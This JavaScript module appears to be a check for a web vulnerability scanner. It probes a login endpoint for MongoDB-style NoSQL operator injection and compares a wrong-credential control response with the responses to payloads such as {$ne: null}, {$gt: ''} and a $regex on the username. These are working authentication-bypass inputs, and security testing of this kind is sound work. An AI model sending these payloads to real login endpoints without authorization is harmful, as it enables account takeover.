'use strict';
const util = require('../util');

module.exports = {
  id: 'nosql-operator-injection',
  name: 'NoSQL operator injection in JSON body',
  category: 'Injection',
  severity: 'High',
  description: 'Sends a JSON body where a string field is replaced by an operator object ({$ne: null}, {$gt: ""}) and compares the response to a control body. Proves MongoDB-style injection only when the operator changes the answer: a 200 alone means nothing, because a login that always returns 200 is not an injection.',
  tags: ['nosql', 'mongodb', 'injection', 'auth-bypass'],
  intrusive: true,
  params: [
    { name: 'path', label: 'Endpoint path', default: '/api/login', placeholder: '/api/login' },
    { name: 'userField', label: 'Username field', default: 'username' },
    { name: 'passField', label: 'Password field', default: 'password' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/api/login');
    const userField = String(ctx.params.userField || 'username');
    const passField = String(ctx.params.passField || 'password');

    const send = (body) => ctx.http(path, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    });

    /* Control: a definitely-wrong credential must fail. Without this the
       operator-object answer cannot be distinguished from "this endpoint says
       yes to everything". */
    const control = await send({ [userField]: `nx-none-${ctx.marker()}`, [passField]: 'wrong-pass' });
    if (!control.ok) { ctx.log(`control failed: ${control.error}`); return; }
    const controlBody = String(control.body || '');
    const controlOk = control.status === 200 && !/invalid|incorrect|failed|denied|unauthor/i.test(controlBody);
    ctx.log(`control → ${control.status}${controlOk ? ' · control already looks successful, cannot prove anything' : ''}`);
    if (controlOk) return;

    /* The wrong-credential request above IS the control, and it is the one that
       makes this class provable: without it "the operator object answered 200"
       cannot be told apart from an endpoint that says yes to everything. Naming
       it here is what puts a control_ref on the experiment - this template ran
       the request and never declared it, so its findings forced a manual
       confirmation. Recorded for the negative direction too (this return is
       below), so a clean scan carries the same evidence. */
    if (typeof ctx.control === 'function') ctx.control('control:wrong-credentials-refused');

    const payloads = [
      { label: '$ne null password', body: { [userField]: 'admin', [passField]: { $ne: null } } },
      { label: '$gt empty password', body: { [userField]: 'admin', [passField]: { $gt: '' } } },
      { label: '$ne null username', body: { [userField]: { $ne: null }, [passField]: { $ne: null } } },
      { label: 'regex username', body: { [userField]: { $regex: '^adm' }, [passField]: { $ne: null } } },
    ];

    for (const payload of payloads) {
      const res = await send(payload.body);
      if (!res.ok) { ctx.log(`${payload.label}: ${res.error}`); continue; }
      const body = String(res.body || '');
      const differs = body !== controlBody;
      const successish = res.status === 200 && differs && !/invalid|incorrect|failed|denied|unauthor/i.test(body);
      ctx.log(`${payload.label} → ${res.status} differs=${differs} success=${successish}`);
      if (!successish) continue;
      ctx.finding({
        severity: 'High',
        title: `NoSQL operator injection bypasses the check in "${userField}"`,
        endpoint: res.url,
        param: userField,
        payload: JSON.stringify(payload.body),
        confidence: 'confirmed',
        evidence: {
          status: res.status,
          control: { status: control.status, rejected: true },
          differsFromControl: true,
          sample: body.slice(0, 300),
          note: 'the operator object changed the answer where a wrong credential failed',
        },
      });
      return;
    }
  },
};